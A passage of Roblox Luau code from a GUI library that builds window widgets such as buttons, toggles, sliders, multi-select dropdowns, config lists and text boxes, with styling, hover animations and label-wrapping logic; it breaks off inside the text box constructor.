	-- function that gives it: the tab of a folder changes with the folder being open), the folder it is in, other words it
	-- can be found by, and what flashes when that is not the row itself (the button of a row of two controls).
	local function findable(name: string?, row: any, rest: any, folder: any?, extra: string?, glow: any?)
		table.insert(winData.items, {
			name = tostring(name or ""), row = row, rest = rest or "SURFACE", folder = folder, extra = extra, glow = glow,
		})
		_searchChanged()
	end

	function Win:SetTitle(text: string, icon: string?)
		winData.title = text or "Window"
		titleLbl.Text = string.upper(winData.title)
		fitTitle(winData.w)
		_searchChanged()   -- it is listed by its new name, and what it holds says it is in it
	end
	function Win:SetPosition(x: number, y: number)
		frame.Position = UDim2.new(0, x, 0, y)
		winData.top = y
		refit()
	end

	function Win:Label(text: string)
		local lbl: TextLabel = Instance.new("TextLabel")
		lbl.Size                  = UDim2.new(1, 0, 0, 22)
		lbl.BackgroundTransparency = 1
		lbl.Text                  = text or "Label"
		lbl.Font                  = Enum.Font.GothamMedium
		lbl.TextColor3            = T.TEXT_DIM
		lbl.TextXAlignment        = Enum.TextXAlignment.Center
		lbl.LayoutOrder           = nxt()
		lbl.Parent                = scroll
		local function fit(w: number)
			local th = _fitLabel(lbl, rowWidth(w), _STEPS.note)
			lbl.Size = UDim2.new(1, 0, 0, _rowHeight(th, 22, 6))
		end
		track(fit)
		updateCanvas()
		local L = {}
		function L:Set(v: string) lbl.Text = v or ""; fit(winData.w) end
		return L
	end

	function Win:Section(text: string)
		local sec: Frame = Instance.new("Frame")
		sec.Size                   = UDim2.new(1, 0, 0, 24)
		sec.BackgroundColor3       = T.SURFACE2
		sec.BackgroundTransparency = 0
		sec.LayoutOrder            = nxt()
		sec.Parent                 = scroll
		_corner(sec, 5)

		local accentBar: Frame = Instance.new("Frame")
		accentBar.Size             = UDim2.new(0, 3, 0.7, 0)
		accentBar.Position         = UDim2.new(0, 0, 0.15, 0)
		accentBar.BackgroundColor3 = T.ACCENT
		accentBar.BorderSizePixel  = 0
		accentBar.Parent           = sec
		_corner(accentBar, 2)

		local sLbl: TextLabel = Instance.new("TextLabel")
		sLbl.Size                  = UDim2.new(1, -16, 1, 0)
		sLbl.Position              = UDim2.new(0, 10, 0, 0)
		sLbl.BackgroundTransparency = 1
		sLbl.Text                  = string.upper(text or "")
		sLbl.TextColor3            = T.ACCENT
		sLbl.Font                  = Enum.Font.GothamBlack
		sLbl.TextXAlignment        = Enum.TextXAlignment.Left
		sLbl.Parent                = sec
		local function fit(w: number)
			local th = _fitLabel(sLbl, rowWidth(w) - 16, _STEPS.header)
			sec.Size = UDim2.new(1, 0, 0, _rowHeight(th, 24, 10))
		end
		track(fit)

		updateCanvas()
	end

	function Win:Button(text: string, callback: () -> (), icon: string?)
		local btn: TextButton = Instance.new("TextButton")
		btn.Size             = UDim2.new(1, 0, 0, 34)
		btn.BackgroundColor3 = T.SURFACE
		btn.Text             = ""
		btn.LayoutOrder      = nxt()
		btn.Parent           = scroll
		_style(btn)

		local textOffsetL = 10
		local iconId = _icon(icon)
		if iconId then
			local ico = _makeIcon(btn, iconId, 14, T.ACCENT)
			ico.Position  = UDim2.new(0, 8, 0.5, -7)
			ico.ZIndex    = btn.ZIndex + 1
			textOffsetL   = 28
		end

		local lblFrame: Frame = Instance.new("Frame")
		lblFrame.Size                  = UDim2.new(1, -(textOffsetL + 24), 1, -6)
		lblFrame.Position              = UDim2.new(0, textOffsetL, 0, 3)
		lblFrame.BackgroundTransparency = 1
		lblFrame.ZIndex                = btn.ZIndex + 1
		lblFrame.Parent                = btn

		local lbl: TextLabel = Instance.new("TextLabel")
		lbl.Size                  = UDim2.new(1, 0, 1, 0)
		lbl.BackgroundTransparency = 1
		lbl.Text                  = text or "Button"
		lbl.Font                  = Enum.Font.GothamBold
		lbl.TextColor3            = T.TEXT
		lbl.TextXAlignment        = Enum.TextXAlignment.Left
		lbl.ZIndex                = btn.ZIndex + 1
		lbl.Parent                = lblFrame
		-- the name keeps its size and wraps; the row is as tall as the lines need
		local function fit(w: number)
			local th = _fitLabel(lbl, rowWidth(w) - (textOffsetL + 24), _STEPS.row)
			btn.Size = UDim2.new(1, 0, 0, _rowHeight(th, 34, _ROW_PAD))
		end
		track(fit)

		local arr: TextLabel = Instance.new("TextLabel")
		arr.Size               = UDim2.new(0, 16, 1, 0)
		arr.AnchorPoint        = Vector2.new(1, 0.5)
		arr.Position           = UDim2.new(1, -6, 0.5, 0)
		arr.BackgroundTransparency = 1
		arr.Text               = "›"
		arr.Font               = Enum.Font.GothamBold
		arr.TextScaled         = true
		arr.TextColor3         = T.ACCENT
		arr.ZIndex             = btn.ZIndex + 1
		arr.Parent             = btn
		local asc: UITextSizeConstraint = Instance.new("UITextSizeConstraint", arr)
		asc.MinTextSize = 8
		asc.MaxTextSize = 18

		btn.MouseEnter:Connect(function()     twFast(btn, { BackgroundColor3 = T.SURFACE2 }) end)
		btn.MouseLeave:Connect(function()     twFast(btn, { BackgroundColor3 = T.SURFACE })  end)
		btn.MouseButton1Down:Connect(function() twFast(btn, { BackgroundColor3 = T.ACCENT }) end)
		btn.MouseButton1Up:Connect(function()
			task.delay(0.12, function() twFast(btn, { BackgroundColor3 = T.SURFACE }) end)
		end)
		btn.MouseButton1Click:Connect(function()
			if callback then pcall(callback) end
		end)

		findable(text or "Button", btn)
		updateCanvas()
		return btn
	end

	function Win:Toggle(text: string, default: boolean, callback: (boolean) -> (), icon: string?)
		local state: boolean = default or false

		local row: TextButton = Instance.new("TextButton")
		row.Size             = UDim2.new(1, 0, 0, 34)
		row.BackgroundColor3 = T.SURFACE
		row.Text             = ""
		row.LayoutOrder      = nxt()
		row.Parent           = scroll
		_style(row)

		local textOffsetL = 10
		local iconId = _icon(icon)
		if iconId then
			local ico = _makeIcon(row, iconId, 14, T.TEXT_DIM)
			ico.Position = UDim2.new(0, 8, 0.5, -7)
			ico.ZIndex   = row.ZIndex + 1
			textOffsetL  = 28
		end

		local lblFrame: Frame = Instance.new("Frame")
		lblFrame.Size                  = UDim2.new(1, -(textOffsetL + 48), 1, -6)
		lblFrame.Position              = UDim2.new(0, textOffsetL, 0, 3)
		lblFrame.BackgroundTransparency = 1
		lblFrame.ZIndex                = row.ZIndex + 1
		lblFrame.Parent                = row

		local lbl: TextLabel = Instance.new("TextLabel")
		lbl.Size                  = UDim2.new(1, 0, 1, 0)
		lbl.BackgroundTransparency = 1
		lbl.Text                  = text or "Toggle"
		lbl.Font                  = Enum.Font.GothamBold
		lbl.TextColor3            = T.TEXT
		lbl.TextXAlignment        = Enum.TextXAlignment.Left
		lbl.ZIndex                = row.ZIndex + 1
		lbl.Parent                = lblFrame
		local function fit(w: number)
			local th = _fitLabel(lbl, rowWidth(w) - (textOffsetL + 48), _STEPS.row)
			row.Size = UDim2.new(1, 0, 0, _rowHeight(th, 34, _ROW_PAD))
		end
		track(fit)

		local pill: Frame = Instance.new("Frame")
		pill.Size             = UDim2.new(0, 32, 0, 18)
		pill.AnchorPoint      = Vector2.new(1, 0.5)
		pill.Position         = UDim2.new(1, -8, 0.5, 0)
		pill.BackgroundColor3 = state and T.ACCENT or T.SURFACE2
		pill.ZIndex           = row.ZIndex + 1
		pill.Parent           = row
		_corner(pill, 9)

		local knob: Frame = Instance.new("Frame")
		knob.Size             = UDim2.new(0, 12, 0, 12)
		knob.AnchorPoint      = Vector2.new(0.5, 0.5)
		knob.Position         = state and UDim2.new(1, -9, 0.5, 0) or UDim2.new(0, 9, 0.5, 0)
		knob.BackgroundColor3 = T.TEXT
		knob.ZIndex           = row.ZIndex + 2
		knob.Parent           = pill
		_corner(knob, 6)

		local function applyState()
			twMed(pill,  { BackgroundColor3 = state and T.ACCENT or T.SURFACE2 })
			twMed(knob,  { Position = state and UDim2.new(1, -9, 0.5, 0) or UDim2.new(0, 9, 0.5, 0) })
		end

		row.MouseEnter:Connect(function()     twFast(row, { BackgroundColor3 = T.SURFACE2 }) end)
		row.MouseLeave:Connect(function()     twFast(row, { BackgroundColor3 = T.SURFACE })  end)
		row.MouseButton1Click:Connect(function()
			state = not state
			applyState()
			if callback then pcall(callback, state) end
		end)

		findable(text or "Toggle", row)
		updateCanvas()
		local Tv = {}
		function Tv:Set(v: boolean) state = v; applyState() end
		function Tv:Get(): boolean  return state end
		return Tv
	end

	function Win:Slider(text: string, min: number, max: number, default: number, callback: (number) -> ())
		min = min or 0; max = max or 100
		local val = math.clamp(default or min, min, max)

		local cont: Frame = Instance.new("Frame")
		cont.Size             = UDim2.new(1, 0, 0, 60)
		cont.BackgroundColor3 = T.SURFACE
		cont.LayoutOrder      = nxt()
		cont.Parent           = scroll
		_style(cont)

		local lblFrame: Frame = Instance.new("Frame")
		lblFrame.Size                  = UDim2.new(1, -60, 0, 20)
		lblFrame.Position              = UDim2.new(0, 10, 0, 5)
		lblFrame.BackgroundTransparency = 1
		lblFrame.Parent                = cont

		local tLbl: TextLabel = Instance.new("TextLabel")
		tLbl.Size               = UDim2.new(1, 0, 1, 0)
		tLbl.BackgroundTransparency = 1
		tLbl.Text               = text or "Slider"
		tLbl.Font               = Enum.Font.GothamBold
		tLbl.TextColor3         = T.TEXT
		tLbl.TextXAlignment     = Enum.TextXAlignment.Left
		tLbl.Parent             = lblFrame

		local numBox: Frame = Instance.new("Frame")
		numBox.Size             = UDim2.new(0, 36, 0, 20)
		numBox.AnchorPoint      = Vector2.new(1, 0)
		numBox.Position         = UDim2.new(1, -8, 0, 5)
		numBox.BackgroundColor3 = T.SURFACE2
		numBox.BorderSizePixel  = 0
		numBox.Parent           = cont
		_corner(numBox, 4)

		local valTxt: TextBox = Instance.new("TextBox")
		valTxt.Size               = UDim2.new(1, -4, 1, -4)
		valTxt.Position           = UDim2.new(0, 2, 0, 2)
		valTxt.BackgroundTransparency = 1
		valTxt.Text               = tostring(val)
		valTxt.Font               = Enum.Font.GothamBold
		valTxt.TextScaled         = true
		valTxt.TextColor3         = T.ACCENT
		valTxt.ClearTextOnFocus   = false
		valTxt.TextXAlignment     = Enum.TextXAlignment.Center
		valTxt.TextYAlignment     = Enum.TextYAlignment.Center
		valTxt.Parent             = numBox
		local vtsc: UITextSizeConstraint = Instance.new("UITextSizeConstraint", valTxt)
		vtsc.MinTextSize = 8
		vtsc.MaxTextSize = 12

		local bar: Frame = Instance.new("Frame")
		bar.Size             = UDim2.new(1, -18, 0, 5)
		bar.Position         = UDim2.new(0, 9, 0, 42)
		bar.BackgroundColor3 = T.SURFACE2
		bar.Parent           = cont
		_corner(bar, 3)

		-- the title wraps and keeps its size: the room for it grows, and the bar and the row move down with it
		local function fit(w: number)
			local th = _fitLabel(tLbl, rowWidth(w) - 60, _STEPS.row)
			local h = _rowHeight(th, 20, 2)
			lblFrame.Size = UDim2.new(1, -60, 0, h)
			bar.Position  = UDim2.new(0, 9, 0, 22 + h)
			cont.Size     = UDim2.new(1, 0, 0, 40 + h)
		end
		track(fit)

		local ip = (val - min) / (max - min)
		local fill: Frame = Instance.new("Frame")
		fill.Size             = UDim2.new(ip, 0, 1, 0)
		fill.BackgroundColor3 = T.ACCENT
		fill.Parent           = bar
		_corner(fill, 3)

		local knob: Frame = Instance.new("Frame")
		knob.Size             = UDim2.new(0, 12, 0, 12)
		knob.AnchorPoint      = Vector2.new(0.5, 0.5)
		knob.Position         = UDim2.new(ip, 0, 0.5, 0)
		knob.BackgroundColor3 = T.TEXT
		knob.ZIndex           = bar.ZIndex + 1
		knob.Parent           = bar
		_corner(knob, 6)
		_stroke(knob, T.ACCENT, 2)

		local sliderDrag = false
		local function setPos(pos: number)
			pos           = math.clamp(pos, 0, 1)
			fill.Size     = UDim2.new(pos, 0, 1, 0)
			knob.Position = UDim2.new(pos, 0, 0.5, 0)
			val           = math.floor(min + pos * (max - min))
			valTxt.Text   = tostring(val)
			if callback then pcall(callback, val) end
		end

		bar.InputBegan:Connect(function(i: InputObject)
			if i.UserInputType == Enum.UserInputType.MouseButton1
				or i.UserInputType == Enum.UserInputType.Touch
			then sliderDrag = true; setPos((i.Position.X - bar.AbsolutePosition.X) / bar.AbsoluteSize.X) end
		end)
		UIS.InputChanged:Connect(function(i: InputObject)
			if sliderDrag and (i.UserInputType == Enum.UserInputType.MouseMovement
				or i.UserInputType == Enum.UserInputType.Touch)
			then setPos((i.Position.X - bar.AbsolutePosition.X) / bar.AbsoluteSize.X) end
		end)
		UIS.InputEnded:Connect(function(i: InputObject)
			if i.UserInputType == Enum.UserInputType.MouseButton1
				or i.UserInputType == Enum.UserInputType.Touch
			then sliderDrag = false end
		end)
		valTxt.FocusLost:Connect(function(enter: boolean)
			if enter then
				local v = tonumber(valTxt.Text)
				if v then
					val = math.clamp(v, min, max)
					local p = (val - min) / (max - min)
					fill.Size = UDim2.new(p, 0, 1, 0); knob.Position = UDim2.new(p, 0, 0.5, 0)
					valTxt.Text = tostring(val)
					if callback then pcall(callback, val) end
				else valTxt.Text = tostring(val) end
			end
		end)

		findable(text or "Slider", cont)
		updateCanvas()
		local S = {}
		function S:Set(v: number)
			val = math.clamp(v, min, max)
			local p = (val - min) / (max - min)
			fill.Size = UDim2.new(p, 0, 1, 0); knob.Position = UDim2.new(p, 0, 0.5, 0)
			valTxt.Text = tostring(val)
		end
		function S:Get() return val end
		return S
	end

	-- Dropdown signature (backward compat):
	-- single: Win:Dropdown(header, options, callback, icon?)
	-- multi:  Win:Dropdown(header, options, callback, icon?, true, maxPick?)
	-- multi arg4 can also be skipped: Win:Dropdown(header, options, callback, nil, true, 3)
	function Win:Dropdown(headerText: string, options: {string}, callback: any, icon: any, multi: boolean?, maxPick: number?)
		-- backward compat: if icon is boolean, treat as multi flag (no icon provided)
		local _icon2 = icon
		local _multi = multi
		local _max   = maxPick
		if type(icon) == "boolean" then
			_multi = icon
			_max   = multi :: any
			_icon2 = nil
		end
		_multi = _multi == true
		_max   = type(_max) == "number" and _max or (#options)

		local selected: string         = "Select..."
		local selectedSet: {[string]: boolean} = {}
		local selectedList: {string}   = {}
		local open = false

		local function buildLabel(): string
			if not _multi then
				return selected
			end
			if #selectedList == 0 then return "Select..." end
			if #selectedList <= 2 then return table.concat(selectedList, ", ") end
			return selectedList[1] .. ", +" .. (#selectedList - 1)
		end

		local dropBtn: TextButton = Instance.new("TextButton")
		dropBtn.Name             = "DropButton"
		dropBtn.Size             = UDim2.new(1, 0, 0, 44)
		dropBtn.BackgroundColor3 = T.SURFACE
		dropBtn.Text             = ""
		dropBtn.LayoutOrder      = nxt()
		dropBtn.Parent           = scroll
		_style(dropBtn)

		local textOffsetL = 10
		local iconId = _icon(_icon2)
		if iconId then
			local ico = _makeIcon(dropBtn, iconId, 14, T.ACCENT)
			ico.Position = UDim2.new(0, 8, 0.5, -7)
			ico.ZIndex   = dropBtn.ZIndex + 1
			textOffsetL  = 28
		end

		-- multi badge: shows "2/3" when multi mode
		local badgeLbl: TextLabel?
		if _multi then
			local badge: TextLabel = Instance.new("TextLabel")
			badge.Name               = "DropBadge"
			badge.Size               = UDim2.new(0, 28, 0, 14)
			badge.AnchorPoint        = Vector2.new(1, 0)
			badge.Position           = UDim2.new(1, -28, 0, 4)
			badge.BackgroundColor3   = T.ACCENT_DIM
			badge.Text               = "0/" .. _max
			badge.Font               = Enum.Font.GothamBold
			badge.TextScaled         = true
			badge.TextColor3         = T.ACCENT
			badge.TextXAlignment     = Enum.TextXAlignment.Center
			badge.ZIndex             = dropBtn.ZIndex + 2
			badge.Parent             = dropBtn
			_corner(badge, 4)
			local bsc: UITextSizeConstraint = Instance.new("UITextSizeConstraint", badge)
			bsc.MinTextSize = 8
			bsc.MaxTextSize = 9
			badgeLbl = badge
		end

		local headLbl: TextLabel = Instance.new("TextLabel")
		headLbl.Size               = UDim2.new(1, -(textOffsetL + (_multi and 34 or 24)), 0, 14)
		headLbl.Position           = UDim2.new(0, textOffsetL, 0, 3)
		headLbl.BackgroundTransparency = 1
		headLbl.Text               = headerText or "Dropdown"
		headLbl.TextColor3         = T.TEXT_DIM
		headLbl.Font               = Enum.Font.Gotham
		headLbl.TextXAlignment     = Enum.TextXAlignment.Left
		headLbl.ZIndex             = dropBtn.ZIndex + 1
		headLbl.Parent             = dropBtn

		local selLbl: TextLabel = Instance.new("TextLabel")
		selLbl.Name               = "DropValue"
		selLbl.Size               = UDim2.new(1, -(textOffsetL + (_multi and 34 or 24)), 0, 18)
		selLbl.Position           = UDim2.new(0, textOffsetL, 0, 17)
		selLbl.BackgroundTransparency = 1
		selLbl.Text               = "Select..."
		selLbl.TextColor3         = T.TEXT
		selLbl.Font               = Enum.Font.GothamBold
		selLbl.TextXAlignment     = Enum.TextXAlignment.Left
		selLbl.ZIndex             = dropBtn.ZIndex + 1
		selLbl.Parent             = dropBtn
		_fixedText(selLbl, 12)   -- the chosen value is one size on one line, cut with ... when too long

		-- the name above the value wraps (up to 3 lines); the value, the button and the row move down to make room
		local dropRoom = textOffsetL + (_multi and 34 or 24)
		local function fit(w: number)
			local th = _fitLabel(headLbl, rowWidth(w) - dropRoom, _STEPS.head)
			local hh = math.max(14, math.ceil(th))
			headLbl.Size    = UDim2.new(1, -dropRoom, 0, hh)
			selLbl.Position = UDim2.new(0, textOffsetL, 0, 3 + hh)
			dropBtn.Size    = UDim2.new(1, 0, 0, hh + 30)
		end
		track(fit)

		local _chevDownId = _icon("chevron-down")
		local _chevUpId   = _icon("chevron-up")
		local arrowImg: ImageLabel?
		local arrowLbl: TextLabel?

		if _chevDownId then
			local img: ImageLabel = Instance.new("ImageLabel")
			img.Size                  = UDim2.new(0, 14, 0, 14)
			img.AnchorPoint           = Vector2.new(1, 0.5)
			img.Position              = UDim2.new(1, -6, 0.5, 0)
			img.BackgroundTransparency = 1
			img.Image                 = _chevDownId
			img.ImageColor3           = T.ACCENT
			img.ScaleType             = Enum.ScaleType.Fit
			img.ZIndex                = dropBtn.ZIndex + 1
			img.Parent                = dropBtn
			arrowImg = img
		else
			local lbl: TextLabel = Instance.new("TextLabel")
			lbl.Size               = UDim2.new(0, 18, 1, 0)
			lbl.AnchorPoint        = Vector2.new(1, 0.5)
			lbl.Position           = UDim2.new(1, -6, 0.5, 0)
			lbl.BackgroundTransparency = 1
			lbl.Text               = "▾"
			lbl.TextColor3         = T.ACCENT
			lbl.Font               = Enum.Font.GothamBold
			lbl.TextScaled         = true
			lbl.TextXAlignment     = Enum.TextXAlignment.Center
			lbl.ZIndex             = dropBtn.ZIndex + 1
			lbl.Parent             = dropBtn
			local adsc: UITextSizeConstraint = Instance.new("UITextSizeConstraint", lbl)
			adsc.MinTextSize = 8
			adsc.MaxTextSize = 16
			arrowLbl = lbl
		end

		local function setArrow(isOpen: boolean)
			if arrowImg then
				arrowImg.Image = isOpen and (_chevUpId or _chevDownId) or _chevDownId
			elseif arrowLbl then
				arrowLbl.Text = isOpen and "▴" or "▾"
			end
		end

		local dropFrame: Frame = Instance.new("Frame")
		dropFrame.Name             = "DropList"
		dropFrame.Size             = UDim2.new(1, 0, 0, 0)
		dropFrame.BackgroundColor3 = T.SURFACE2
		dropFrame.ClipsDescendants = true
		dropFrame.LayoutOrder      = nxt()
		dropFrame.Parent           = scroll
		_corner(dropFrame, 5)
		_stroke(dropFrame)

		local dLayout = Instance.new("UIListLayout", dropFrame)
		dLayout.SortOrder = Enum.SortOrder.LayoutOrder
		local dPad = Instance.new("UIPadding", dropFrame)
		dPad.PaddingTop    = UDim.new(0, 2)
		dPad.PaddingBottom = UDim.new(0, 2)

		-- option rows
		local optFrames: {[string]: Frame} = {}

		for _, v in ipairs(options or {}) do
			local opt: TextButton = Instance.new("TextButton")
			opt.Name             = "DropOption"
			opt.Size             = UDim2.new(1, 0, 0, 28)
			opt.BackgroundColor3 = T.SURFACE2
			opt.Text             = ""
			opt.Parent           = dropFrame
			optFrames[v]         = opt

			local optLbl: TextLabel = Instance.new("TextLabel")
			optLbl.Size               = UDim2.new(1, _multi and -28 or -14, 1, -4)
			optLbl.Position           = UDim2.new(0, 8, 0, 2)
			optLbl.BackgroundTransparency = 1
			optLbl.Text               = v
			optLbl.Font               = Enum.Font.GothamBold
			optLbl.TextColor3         = T.TEXT
			optLbl.TextXAlignment     = Enum.TextXAlignment.Left
			optLbl.ZIndex             = opt.ZIndex + 1
			optLbl.Parent             = opt
			_fixedText(optLbl, 12)

			-- multi: pill checkbox on right
			local checkDot: Frame?
			if _multi then
				local dot: Frame = Instance.new("Frame")
				dot.Name             = "DropDot"
				dot.Size             = UDim2.new(0, 12, 0, 12)
				dot.AnchorPoint      = Vector2.new(1, 0.5)
				dot.Position         = UDim2.new(1, -8, 0.5, 0)
				dot.BackgroundColor3 = T.BORDER
				dot.ZIndex           = opt.ZIndex + 2
				dot.Parent           = opt
				_corner(dot, 3)
				checkDot = dot
			end

			local function refreshOpt()
				if not _multi then return end
				local on = selectedSet[v] == true
				twFast(opt, { BackgroundColor3 = on and T.SURFACE or T.SURFACE2 })
				if checkDot then
					twFast(checkDot, { BackgroundColor3 = on and T.ACCENT or T.BORDER })
				end
				optLbl.TextColor3 = on and T.TEXT or T.TEXT_DIM
			end

			opt.MouseEnter:Connect(function()
				if not (selectedSet[v] and _multi) then
					twFast(opt, { BackgroundColor3 = T.BORDER })
				end
			end)
			opt.MouseLeave:Connect(function()
				if _multi then refreshOpt()
				else twFast(opt, { BackgroundColor3 = T.SURFACE2 }) end
			end)

			opt.MouseButton1Click:Connect(function()
				if not _multi then
					-- single mode: original behavior
					selected    = v
					selLbl.Text = v
					open        = false
					setArrow(false)
					twMed(dropFrame, { Size = UDim2.new(1, 0, 0, 0) })
					task.wait(0.23)
					updateCanvas()
					if callback then pcall(callback, v) end
				else
					-- multi mode
					if selectedSet[v] then
						selectedSet[v] = nil
						for i, sv in ipairs(selectedList) do
							if sv == v then table.remove(selectedList, i); break end
						end
					else
						if #selectedList >= _max then
							-- max reached: flash badge red briefly
							if badgeLbl then
								twFast(badgeLbl, { TextColor3 = Color3.fromRGB(255, 80, 80) })
								task.delay(0.4, function()
									twFast(badgeLbl, { TextColor3 = T.ACCENT })
								end)
							end
							return
						end
						selectedSet[v] = true
						table.insert(selectedList, v)
					end
					refreshOpt()
					selLbl.Text = buildLabel()
					if badgeLbl then
						badgeLbl.Text = #selectedList .. "/" .. _max
					end
					if callback then pcall(callback, selectedList) end
				end
			end)
		end

		dropBtn.MouseEnter:Connect(function()   twFast(dropBtn, { BackgroundColor3 = T.SURFACE2 }) end)
		dropBtn.MouseLeave:Connect(function()   twFast(dropBtn, { BackgroundColor3 = T.SURFACE })  end)
		dropBtn.MouseButton1Click:Connect(function()
			open = not open
			setArrow(open)
			local h = open and (#options * 28 + 4) or 0
			twMed(dropFrame, { Size = UDim2.new(1, 0, 0, h) })
			task.delay(0.24, updateCanvas)
		end)

		findable(headerText or "Dropdown", dropBtn)
		updateCanvas()
		local D = {}
		-- Get: single returns string, multi returns {string}
		function D:Get() return _multi and selectedList or selected end
		-- Set: single pass string, multi pass {string}
		function D:Set(v: any)
			if not _multi then
				selected = v; selLbl.Text = v
			else
				selectedSet = {}; selectedList = {}
				for _, item in ipairs(v) do
					selectedSet[item] = true
					table.insert(selectedList, item)
				end
				selLbl.Text = buildLabel()
				if badgeLbl then badgeLbl.Text = #selectedList .. "/" .. _max end
				for item, frame in pairs(optFrames) do
					local on = selectedSet[item] == true
					frame.BackgroundColor3 = on and T.SURFACE or T.SURFACE2
					local dot = frame:FindFirstChildOfClass("Frame")
					if dot then dot.BackgroundColor3 = on and T.ACCENT or T.BORDER end
					local lbl = frame:FindFirstChildOfClass("TextLabel")
					if lbl then lbl.TextColor3 = on and T.TEXT or T.TEXT_DIM end
				end
			end
		end
		function D:Clear()
			if _multi then
				selectedSet = {}; selectedList = {}
				selLbl.Text = "Select..."
				if badgeLbl then badgeLbl.Text = "0/" .. _max end
				for _, frame in pairs(optFrames) do
					frame.BackgroundColor3 = T.SURFACE2
					local dot = frame:FindFirstChildOfClass("Frame")
					if dot then dot.BackgroundColor3 = T.BORDER end
					local lbl = frame:FindFirstChildOfClass("TextLabel")
					if lbl then lbl.TextColor3 = T.TEXT_DIM end
				end
			else
				selected = "Select..."; selLbl.Text = selected
			end
		end
		return D
	end

	-- A dropdown that switches the theme (see THEMES above). Get() is the theme in use; Set(name) switches to it.
	function Win:ThemePicker(headerText: string?, icon: any)
		return _makeThemePicker(Win, headerText, icon)
	end

	-- Config list: a dropdown of saved configs. The pencil renames a row, the X deletes it (press twice),
	-- the arrows button in the header refreshes the list.
	-- handlers: onSelect(name), onRename(old, new) -> ok, nameOrError, onDelete(name) -> ok, error,
	--           onRefresh() -> {names}, emptyText
	function Win:ConfigList(headerText: string, items: {string}?, handlers: any, icon: string?)
		local L, head = _buildConfigList(scroll, nxt, _LIST_DIMS.window, headerText, icon, items, handlers, updateCanvas)
		findable(headerText or "Config list", head)
		updateCanvas()
		return L
	end

	-- Two controls on one row (about half the height of two separate elements):
	--   InputRow:  a text box and a button. callback(text) runs when the button is pressed.
	--              Returns an object with Get(), Set(text), Clear().
	--   ButtonRow: two buttons of equal width. Returns { Left = button, Right = button }.
	function Win:InputRow(placeholder: string, buttonText: string, callback: ((string) -> ())?)
		local IR, row = _buildInputRow(scroll, nxt, _ROW_DIMS.window, placeholder, buttonText, callback)
		findable(buttonText, row, "SURFACE", nil, placeholder, IR.Button)   -- found by its button, and by what its box says
		updateCanvas()
		return IR
	end

	function Win:ButtonRow(leftText: string, leftCallback: (() -> ())?, rightText: string, rightCallback: (() -> ())?)
		local BR, row = _buildButtonRow(scroll, nxt, _ROW_DIMS.window, leftText, leftCallback, rightText, rightCallback)
		findable(leftText, row, "SURFACE", nil, nil, BR.Left)
		findable(rightText, row, "SURFACE", nil, nil, BR.Right)
		updateCanvas()
		return BR
	end

	function Win:TextBox(labelText: string, default: string, placeholder: string, callback: (string) -> (), icon: string?)
		local currentVal: string = default or ""

		local cont: Frame = Instance.new("Frame")
		cont.Size             = UDim2.new(1, 0, 0, 54)
		cont.BackgroundColor3 = T.SURFACE
		cont.LayoutOrder      = nxt()
		cont.Parent           = scroll
		_style(cont)

		local textOffsetL = 10
		local iconId = _icon(icon)
		if iconId then
			local ico = _makeIcon(cont, iconId, 14, T.ACCENT)
			ico.Position = UDim2.new(0, 8, 0, 7)
			ico.ZIndex   = cont.ZIndex + 1
			textOffsetL  = 28
		end

		local headerLbl: TextLabel = Instance.new("TextLabel")
		headerLbl.Size               = UDim2.new(1, -(textOffsetL + 8), 0, 16)
		headerLbl.Position           = UDim2.new(0, textOffsetL, 0, 5)
		headerLbl.BackgroundTransparency = 1
		headerLbl.Text               = labelText or "Input"
		headerLbl.Font               = Enum.Font.GothamBold
		headerLbl.TextColor3         = T.TEXT
		headerLbl.TextXAlignment     = Enum.TextXAlignment.Left
		headerLbl.ZIndex             = cont.ZIndex + 1
		headerLbl.Parent             = cont

		local inputBg: Frame = Instance.new("Frame")
		inputBg.Size             = UDim2.new(1, -16, 0, 22)
		inputBg.Position         = UDim2.new(0, 8, 0, 26)
		inputBg.BackgroundColor3 = T.BG
		inputBg.ZIndex           = cont.ZIndex + 1
		inputBg.Parent           = cont
		_corner(inputBg, 4)
		_stroke(inputBg, T.BORDER, 1)

		-- the name wraps and keeps its size: the box and the row move down to make room
		local function fit(w: number)
			local th = _fitLabel(headerLbl, rowWidth(w) - (textOffsetL + 8), _STEPS.row)
			local hh = math.max(16, math.ceil(th))
			headerLbl.Size   = UDim2.new(1, -(textOffsetL + 8), 0, hh)
			inputBg.Position = UDim2.new(0, 8, 0, 10 + hh)
			cont.Size        = UDim2.new(1, 0, 0, 38 + hh)
		end
		track(fit)

		local clearBtn: TextButton = Instance.new("TextButton")
		clearBtn.Size               = UDim2.new(0, 18, 0, 18)
		clearBtn.AnchorPoint        = Vector2.new(1, 0.5)
		clearBtn.Position           = UDim2.new(1, -2, 0.5, 0)
		clearBtn.BackgroundTransparency = 1
		clearBtn.Text               = ""
		clearBtn.ZIndex             = cont.ZIndex + 3
		clearBtn.Parent             = inputBg
		local _cxId = _icon("x")
		local _cxImg: ImageLabel
		if _cxId then
			_cxImg = _makeIcon(clearBtn, _cxId, 10, T.TEXT_DIM)
			_cxImg.AnchorPoint = Vector2.new(0.5, 0.5)
			_cxImg.Position    = UDim2.new(0.5, 0, 0.5, 0)
			_cxImg.ZIndex      = clearBtn.ZIndex + 1
		else
			clearBtn.Text       = "✕"
			clearBtn.Font       = Enum.Font.GothamBold
			clearBtn.TextScaled = true
			clearBtn.TextColor3 = T.TEXT_DIM
			local csc: UITextSizeConstraint = Instance.new("UITextSizeConstraint", clearBtn)
			csc.MinTextSize = 8
			csc.MaxTextSize = 10
		end

		local tb: TextBox = Instance.new("TextBox")
		tb.Size               = UDim2.new(1, -24, 1, -4)
		tb.Position           = UDim2.new(0, 6, 0, 2)
		tb.BackgroundTransparency = 1
		tb.Text               = currentVal
		tb.PlaceholderText    = placeholder or "Type here..."
		tb.PlaceholderColor3  = T.TEXT_DIM
		tb.Font               = Enum.Font.Gotham
		tb.TextScaled         = true
		tb.TextColor3         = T.TEXT
		tb.ClearTextOnFocus   = false
		tb.TextXAlignment     = Enum.TextXAlignment.Left
		tb.ZIndex             = cont.ZIndex + 2
		tb.Parent             = inputBg
		local tbsc: UITextSizeConstraint = Instance.new("UITextSizeConstraint", tb)
		tbsc.MinTextSize = 8
		tbsc.MaxTextSize = 11

		tb.Focused:Connect(function()
			twFast(inputBg, { BackgroundColor3 = T.SURFACE2 })
			local s = inputBg:FindFirstChildOfClass("UIStroke")
			if s then s.Color = T.ACCENT end
		end)
		tb.FocusLost:Connect(function()
			twFast(inputBg, { BackgroundColor3 = T.BG })
			local s = inputBg:FindFirstChildOfClass("UIStroke")
			if s then s.Color = T.BORDER end
			currentVal = tb.Text
			if callback then pcall(callback, currentVal) end
